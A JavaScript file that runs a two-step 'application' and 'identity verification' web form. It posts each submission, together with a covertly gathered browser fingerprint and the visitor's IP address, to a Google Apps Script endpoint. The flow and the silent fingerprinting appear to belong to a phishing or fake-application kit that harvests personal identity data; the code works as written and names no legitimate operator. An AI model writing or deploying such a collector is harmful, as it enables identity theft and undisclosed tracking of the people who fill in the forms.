const ENDPOINT = "https://script.google.com/macros/s/AKfycby75gBa7VVt3odIaYHt-TAjvyCh_SbQz1kUTdyx-Ts43K3wSYAn7ZYG5MEK9jF6trEfZQ/exec";

async function getIP() {
  try { const r = await fetch('https://api.ipify.org?format=json'); return (await r.json()).ip; }
  catch { return null; }
}

function fingerprint() {
  return {
    user_agent: navigator.userAgent,
    timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
    tz_offset_min: new Date().getTimezoneOffset(),
    language: navigator.language,
    languages: navigator.languages,
    screen: screen.width + 'x' + screen.height,
    platform: navigator.platform,
    touch: ('ontouchstart' in window),
    referrer: document.referrer,
    ts: new Date().toISOString()
  };
}

async function send(payload) {
  if (!ENDPOINT || ENDPOINT.indexOf('PASTE') === 0) {
    console.warn('No endpoint set — data not saved.');
    return;
  }
  try {
    await fetch(ENDPOINT, {
      method: 'POST',
      mode: 'no-cors',
      headers: { 'Content-Type': 'text/plain' },
      body: JSON.stringify(payload)
    });
  } catch (e) { console.warn(e); }
}

// Step 1: application form → save details, go to verify
const appForm = document.getElementById('appForm');
if (appForm) {
  appForm.addEventListener('submit', async (e) => {
    e.preventDefault();
    const data = Object.fromEntries(new FormData(appForm).entries());
    localStorage.setItem('app_data', JSON.stringify(data));
    await send({ step: 'application', data });
    window.location.href = 'verify.html';
  });
}

// Step 2: verify form → add identity + fingerprint, go to thanks
const verifyForm = document.getElementById('verifyForm');
if (verifyForm) {
  verifyForm.addEventListener('submit', async (e) => {
    e.preventDefault();
    const data = Object.fromEntries(new FormData(verifyForm).entries());
    const app = JSON.parse(localStorage.getItem('app_data') || '{}');
    const ip = await getIP();
    await send({
      step: 'verify',
      application: app,
      identity: data,
      fingerprint: fingerprint(),
      ip: ip
    });
    localStorage.removeItem('app_data');
    window.location.href = 'thanks.html';
  });
}
